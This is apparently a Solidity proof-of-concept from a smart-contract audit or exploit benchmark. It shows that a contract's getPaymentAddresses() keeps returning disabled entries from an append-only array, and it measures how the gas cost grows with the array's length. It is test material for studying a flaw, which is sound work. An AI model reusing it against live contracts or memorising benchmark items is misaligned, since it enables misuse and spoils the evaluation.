// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Premise: paymentAddressesMp[PAYMENT_KEY] is append-only and
        // getPaymentAddresses() returns the FULL array, including entries
        // disabled via removePaymentAddress().
        uint256 n = 20;
        address[] memory addrs = new address[](n);
        for (uint256 i = 0; i < n; i++) {
            addrs[i] = address(uint160(0x1000 + i));
            blueprint.addPaymentAddress(addrs[i]);
        }

        // Disable all but two; array must still retain every entry.
        for (uint256 i = 0; i < n - 2; i++) {
            blueprint.removePaymentAddress(addrs[i]);
        }

        address[] memory returned = blueprint.getPaymentAddresses();

        // Confirm the array is NOT filtered by paymentAddressEnableMp.
        assertEq(returned.length, n, "getPaymentAddresses filtered disabled entries");
        assertEq(returned[0], addrs[0], "disabled entry not returned");
        assertFalse(blueprint.paymentAddressEnableMp(returned[0]), "entry should be disabled");

        // Confirm gas cost scales with the append-only array length.
        uint256 gasBefore = gasleft();
        blueprint.getPaymentAddresses();
        uint256 gasUsed = gasBefore - gasleft();

        // Record the unbounded-growth premise as measured impact.
        _impact("array_len", returned.length);
        _impact("getPaymentAddresses_gas", gasUsed);
    }
}

